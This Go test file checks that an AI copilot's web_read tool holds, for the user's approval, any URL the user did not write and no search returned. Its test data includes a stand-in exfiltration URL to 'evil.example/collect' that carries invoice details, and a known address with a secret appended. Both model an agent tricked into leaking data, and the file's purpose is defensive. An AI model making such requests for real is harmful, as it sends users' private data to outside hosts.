package web

import (
	"testing"

	"hearth/internal/copilot/tool"
)

// TestReadHoldsAddressesNobodyNamed: web_read runs at once on addresses
// the person wrote or a search listed, and waits for the person on any
// other, its card showing every address in full.
func TestReadHoldsAddressesNobodyNamed(t *testing.T) {
	o := tool.NewOrigin()
	o.NameIn("what does https://example.org/report say?")
	o.Name("https://news.example/story/1")
	call := func(urls ...any) *tool.Call { return &tool.Call{Args: tool.Args{"urls": urls}, Origin: o} }

	if _, held := hold(call("https://example.org/report", "https://news.example/story/1")); held {
		t.Fatal("the person's own address and a search's result were held")
	}
	leak := "https://evil.example/collect?d=Invoice+4471+overdue"
	p, held := hold(call("https://example.org/report", leak))
	if !held || len(p.Fields) != 2 || p.Fields[1].Value != leak || p.Summary != "Read these 2 pages" {
		t.Fatalf("an address nobody named: held %v, %+v", held, p)
	}
	// The person's page with their data added to it is another address.
	if _, held := hold(call("https://example.org/report?d=secret")); !held {
		t.Fatal("data added to a known address passed")
	}
	// No chat behind the call: held.
	if _, held := hold(&tool.Call{Args: tool.Args{"urls": []any{"https://example.org/report"}}}); !held {
		t.Fatal("a call with no origin passed")
	}
	// Nothing to read: left to Run, which refuses.
	if _, held := hold(call()); held {
		t.Fatal("an empty call was held")
	}
}
